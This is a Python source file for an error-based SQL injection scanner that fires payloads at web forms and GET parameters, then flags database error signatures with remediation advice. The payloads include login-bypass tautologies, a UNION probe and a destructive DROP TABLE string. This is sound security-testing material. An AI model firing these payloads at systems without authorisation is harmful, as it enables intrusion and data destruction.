

import requests

DB_ERROR_SIGNATURES = [
    "you have an error in your sql syntax",   # MySQL
    "warning: mysql",                          # MySQL (PHP warnings)
    "unclosed quotation mark",                 # MSSQL
    "quoted string not properly terminated",   # Oracle
    "sqlite3.OperationalError",                # SQLite
    "psycopg2.errors",                         # PostgreSQL
    "pg_query()",                              # PostgreSQL (PHP)
    "ORA-01756",                                # Oracle
]

SQLI_PAYLOADS = [
    "'",
    "\" ",
    "' OR '1'='1",
    "' OR 1=1--",
    "\" OR \"1\"=\"1",
    "'; DROP TABLE users--",
    "' UNION SELECT NULL--",
]


def load_payloads(path=None):
    if not path:
        return SQLI_PAYLOADS
    with open(path, "r", encoding="utf-8") as f:
        return [line.strip() for line in f if line.strip()]


def _looks_vulnerable(response_text):
    lowered = response_text.lower()
    for signature in DB_ERROR_SIGNATURES:
        if signature.lower() in lowered:
            return signature
    return None


def test_form(session, form, base_url, payloads):
    findings = []
    method = form["method"].lower()
    action = form["action"] or base_url

    for payload in payloads:
        data = {}
        for field in form["inputs"]:
            if not field["name"]:
                continue
            data[field["name"]] = payload

        try:
            if method == "post":
                resp = session.post(action, data=data, timeout=10)
            else:
                resp = session.get(action, params=data, timeout=10)
        except requests.RequestException:
            continue

        signature = _looks_vulnerable(resp.text)
        if signature:
            findings.append({
                "type": "SQL Injection",
                "severity": "Critical",
                "url": action,
                "method": method.upper(),
                "payload": payload,
                "evidence": f"Response contained database error signature: '{signature}'",
                "remediation": (
                    "Use parameterized queries / prepared statements instead of "
                    "string-concatenated SQL. Never build queries from raw user input."
                ),
            })
            break

    return findings


def test_get_param(session, url, param_name, payloads):
    findings = []
    for payload in payloads:
        try:
            resp = session.get(url, params={param_name: payload, "Submit": "Submit"}, timeout=10)
        except requests.RequestException:
            continue

        signature = _looks_vulnerable(resp.text)
        if signature:
            findings.append({
                "type": "SQL Injection",
                "severity": "Critical",
                "url": resp.url,
                "method": "GET",
                "payload": payload,
                "evidence": f"Response contained database error signature: '{signature}'",
                "remediation": (
                    "Use parameterized queries / prepared statements instead of "
                    "string-concatenated SQL. Never build queries from raw user input."
                ),
            })
            break
    return findings
